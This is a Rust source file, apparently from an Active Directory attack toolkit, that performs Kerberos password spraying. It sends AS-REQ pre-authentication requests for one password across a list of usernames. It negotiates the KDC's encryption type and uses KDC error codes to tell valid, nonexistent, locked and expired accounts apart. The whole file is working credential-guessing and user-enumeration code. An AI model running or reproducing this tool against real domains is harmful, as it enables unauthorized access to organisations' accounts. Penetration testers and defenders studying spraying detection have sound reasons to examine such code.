#![allow(clippy::field_reassign_with_default, clippy::vec_init_then_push)]
use super::*;

/// Result of a single spray attempt.
#[derive(Debug, Clone)]
pub struct SprayResult {
    pub username: String,
    pub success: bool,
    pub note: &'static str,
}

/// Spray a single password against a list of usernames via Kerberos AS-REQ.
/// Uses RC4-HMAC pre-auth - if credentials are correct the KDC returns AS-REP (success).
/// Error code 24 (KDC_ERR_PREAUTH_FAILED) or 31 -> wrong password, user exists.
/// Error code 18 -> account disabled/locked.
/// Returns one SprayResult per username.
pub async fn spray_kerberos(
    dc: &str,
    port: u16,
    domain: &str,
    usernames: &[String],
    password: &str,
    delay_ms: u64,
) -> Vec<SprayResult> {
    let mut results = Vec::new();
    for username in usernames {
        let res = spray_one(dc, port, domain, username, password).await;
        results.push(res);
        if delay_ms > 0 {
            tokio::time::sleep(Duration::from_millis(delay_ms)).await;
        }
    }
    results
}

fn spray_result(username: &str, success: bool, note: &'static str) -> SprayResult {
    SprayResult {
        username: username.to_string(),
        success,
        note,
    }
}

fn note_for_error(code: Option<i32>) -> &'static str {
    match code {
        Some(6) => "user not found",
        Some(18) => "account disabled/locked",
        Some(23) => "password expired (may be valid!)",
        Some(24) => "wrong password",
        Some(25) => "preauth required (expected)",
        Some(37) => "clock skew too large",
        _ => "unknown error",
    }
}

async fn spray_one(
    dc: &str,
    port: u16,
    domain: &str,
    username: &str,
    password: &str,
) -> SprayResult {
    let realm = domain.to_uppercase();

    // Negotiate the KDC's etype + salt first so pre-auth is encrypted with an
    // algorithm the KDC accepts - otherwise a valid password is misreported on an
    // RC4-disabled (AES-only) domain.
    let askey = match probe_etype_info(dc, port, &realm, username).await {
        Probe::NotFound => return spray_result(username, false, "user not found"),
        Probe::Network => return spray_result(username, false, "network error"),
        Probe::OtherError(code) => {
            return spray_result(username, false, note_for_error(Some(code)))
        }
        Probe::AsRepReturned => {
            // DONT_REQUIRE_PREAUTH - the KDC returns an AS-REP without validating
            // the password, so spray cannot confirm the credential here.
            return spray_result(
                username,
                false,
                "no-preauth account (not validated by spray)",
            );
        }
        Probe::PreauthRequired(entries) => {
            match select_key(&entries, password, None, &realm, username) {
                Ok(k) => k,
                Err(_) => return spray_result(username, false, "etype negotiation failed"),
            }
        }
    };

    let mut rng = rand::thread_rng();
    let nonce: u32 = rng.gen();
    let mut req_body = KdcReqBody::default();
    req_body.realm = Realm::from(realm.as_str());
    req_body.nonce = nonce;
    req_body.cname = Some(PrincipalName {
        name_type: NT_PRINCIPAL,
        name_string: vec![KerberosString::from(username.to_string())],
    });
    req_body.sname = Some(PrincipalName {
        name_type: NT_SRV_INST,
        name_string: vec![
            KerberosString::from("krbtgt".to_string()),
            KerberosString::from(realm.clone()),
        ],
    });
    req_body.till = KerberosTime::from(chrono::Utc::now() + chrono::Duration::days(1));
    let mut etypes: SequenceOf<i32> = SequenceOf::default();
    etypes.push(askey.etype);
    req_body.etypes = etypes;

    let padata = build_preauth_padata_etype(&askey).ok();

    let as_req = AsReq {
        pvno: 5,
        msg_type: 10,
        padata,
        req_body,
    };
    let req_bytes = AsReq::build(&as_req);

    let raw = match send_kerberos_tcp(dc, port, &req_bytes).await {
        Ok(r) => r,
        Err(_) => return spray_result(username, false, "network error"),
    };

    // Success: AS-REP returned -> the pre-auth decrypted, password is valid.
    if <AsRep as Asn1Object>::parse(&raw).is_ok() {
        return spray_result(username, true, "valid credentials");
    }
    spray_result(
        username,
        false,
        note_for_error(extract_krb_error_code(&raw)),
    )
}
